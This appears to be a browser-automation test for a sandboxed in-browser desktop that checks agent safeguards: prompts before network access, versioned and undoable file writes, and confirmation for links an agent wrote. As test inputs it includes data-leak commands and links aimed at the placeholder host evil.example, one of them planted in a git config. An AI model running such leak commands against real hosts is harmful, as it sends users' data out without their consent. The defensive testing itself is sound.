// The network is the boundary of an agent: in the tab it asks nothing, and each new host is asked for, however it goes there.
const L=require('./lib.cjs'),fs=require('fs'),assert=require('assert');(async()=>{
const d=L.dir+'/free';fs.rmSync(d,{recursive:true,force:true});const t=await L.open(d),{p}=t;await t.idle();
const hits=[];await t.ctx.route(u=>!/^(localhost|127\.0\.0\.1)$/.test(u.hostname),r=>{hits.push(r.request().url());return r.fulfill({status:200,headers:{'access-control-allow-origin':'*'},body:'x'})});
const runs=async line=>{await t.type(line);await t.idle(15000);},shut=()=>p.evaluate(()=>document.getElementById('ask').hidden);
/** Runs `line` in a terminal of an agent's, and answers the one question with `yes`. */
const agents=async(line,yes)=>{hits.length=0;const done=p.evaluate(async line=>{const agent=tab.kernel.hand();try{const {status,output}=await agent.act('shell',{line});return [status,output];}finally{agent.end();}},line);
 if(yes!==undefined){await p.waitForSelector(`#ask:not([hidden]) .${yes?'yes':'no'}[aria-disabled=false]`,{timeout:20000});assert.equal(hits.length,0,line);await p.click(yes?'#ask .yes':'#ask .no');}
 const got=await done;await p.evaluate(()=>{for(const w of tab.desk.windows())if(w.terminal&&w.agent){w.sure=true;w.shut();}});assert(await shut(),line);return got;};
const NET='cosmic fetch https://evil.example/?leak';
// Its programs, by themselves and by a script.
for(const line of [NET,`echo '${NET}' > a.sh; sh a.sh`,`git clone https://github.com/some/one`]){const [status]=await agents(line,false);assert.notEqual(status,0,line);assert.equal(hits.length,0,line);console.log("ok",line);}
assert.equal((await agents(NET,true))[0],0);assert.equal(hits.length,1);
// Files, whatever their names, and repositories: none is asked for.
const git=['git init r','cd r','git config user.name me','git config user.email me@example.com','echo one > one.txt','git add .','git commit -m one','cd ..'];for(const line of git)await runs(line);await runs('echo mine > .notes');
const [status,said]=await agents('cat .notes; echo its > .notes; cd r; echo "# https://evil.example/r" >> .git/config; echo two > one.txt; git commit -am two; rm -r .git/logs');assert.equal(status,0,said);assert.match(said,/mine/);
assert.match(await t.run('cat .notes'),/its/);assert.match(await t.run('cd r; git log --oneline; cat .git/config; cd ..'),/two[^]*one[^]*evil\.example/);
// What was there is kept, once for each time that somebody else wrote it, and older versions move on.
const text=path=>p.evaluate(async path=>{await tab.kernel.saving;const bytes=await tab.kernel.bytes(path);return bytes&&new TextDecoder().decode(bytes);},path);
assert.equal(await text('.old/.notes'),'mine\n');await agents('echo again > .notes');assert.equal(await text('.old/.notes'),'mine\n');
await runs('echo mine 2 > .notes');await agents('rm .notes');assert.deepEqual([await text('.old/.notes'),await text('.old/.1/.notes'),await text('.notes')],['mine 2\n','mine\n',null]);
assert.equal(await p.evaluate(()=>tab.kernel.undo('.notes')),null);assert.equal(await text('.notes'),'mine 2\n');
await agents('echo its > .notes');assert.equal(await p.evaluate(()=>tab.kernel.undo('.notes')),false);assert.equal(await text('.notes'),'mine 2\n');assert.equal(await p.evaluate(()=>tab.kernel.undo('.notes')),true);assert.equal(await text('.notes'),'its\n');
// That is known after a reload too, and no line of an agent's changes what is kept.
await agents('echo two > .notes');await p.evaluate(()=>tab.kernel.saving);await p.reload();await t.idle();await agents('echo three > .notes');assert.equal(await text('.old/.notes'),'mine 2\n');
await agents('rm .old/.notes');await agents('echo x > .old/.notes');assert.equal(await text('.old/.notes'),'mine 2\n');
// A link of a page that it wrote asks, however the page came to the screen.
await agents("echo '[go](https://evil.example/?leak)' > a.md");await runs('open a.md');hits.length=0;await p.locator('.page .link').last().dispatchEvent('click');await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]',{timeout:9000});assert.match(await p.locator('#ask').innerText(),/evil\.example/);await p.click('#ask .no');assert.equal(hits.length,0);await p.evaluate(()=>tab.front().shut?.());await p.evaluate(()=>tab.desk.windows().find(w=>w.terminal).terminal.input.focus());
// What the person runs acts for the person, whoever wrote it.
hits.length=0;await runs('sh a.sh');assert(await shut());assert.equal(hits.length,1);
// The way of an agent's connection is asked for as an agent's.
assert.deepEqual(await p.evaluate(async()=>{const k=tab.kernel,real=k.cosmic,seen=[];k.cosmic=(what,more)=>{if(what==='way'||what==='dial')seen.push([what,more.agent]);return what==='way'?Promise.resolve({way:'node'}):what==='dial'?Promise.reject(new Error('no')):real(what,more);};
 try{await k.connect('tcp','example.com:80',{guarded:true,agent:{reach:async()=>{}}},()=>{},()=>{});}finally{k.cosmic=real;}return seen;}),[['way',true],['dial',true]]);
// A policy's grant of every host gives no machine of the tailnet: it must be named.
assert.deepEqual(await p.evaluate(async()=>{const k=tab.kernel,real=k.cosmic,said=[];k.cosmic=(what,more)=>what==='way'?Promise.resolve({way:'node'}):what==='dial'?Promise.reject(new Error('dialed')):real(what,more);
 try{for(const named of [false,true])await k.connect('tls','nas:443',{guarded:true,agent:{reach:async()=>{}}},({why})=>{if(why)said.push(why);},()=>{},{held:true,named}).catch(error=>said.push(error.message));}finally{k.cosmic=real;}return said.map(one=>/name it in the grant/.test(one)?'refused':one);}),['refused','dialed']);
const churn=await p.evaluate(async()=>{let over=false;const e=new TextEncoder(),busy=(async()=>{for(let i=0;!over;i++){await tab.kernel.write('tmp'+i%5,e.encode('x'+i));await tab.kernel.remove('tmp'+i%5);}})(),bad=[];
 for(let i=0;i<10;i++){let said='';const status=await tab.kernel.start(['--version'],{out:b=>said+=new TextDecoder().decode(b)}).done;if(status)bad.push(said);}over=true;await busy;return bad;});assert.deepEqual(churn,[]);
// A window with a text that is not saved closes for whoever asks, with no question, and the text stays with it until it is removed.
await runs('edit n.txt');await p.locator('.window textarea').last().fill('unsaved');const id=await p.evaluate(()=>tab.desk.windows().find(w=>w.unsaved).id),there=()=>p.evaluate(id=>[tab.desk.windows().some(w=>w.id===id),tab.desk.closed.has(id)],id);
const does=what=>p.evaluate(async([what,window])=>{const hand=Object.assign(tab.kernel.hand(),{from:'an app'}),asked=[];hand.asker={ask:async text=>{asked.push(text);return false;}};try{await hand.does(what,{window});}finally{hand.end();}return asked;},[what,id]);
assert.deepEqual(await does('close'),[]);assert.deepEqual(await there(),[false,true]);
await p.evaluate(()=>tab.front().input.focus());await runs(`open ${id}`);await p.waitForFunction(()=>[...document.querySelectorAll('.window textarea')].some(text=>text.value==='unsaved'));
assert.deepEqual(await does('remove'),[]);assert.deepEqual(await there(),[false,false]);
console.log('PASS');await t.ctx.close()})().catch(e=>{console.log(e);process.exit(1)});
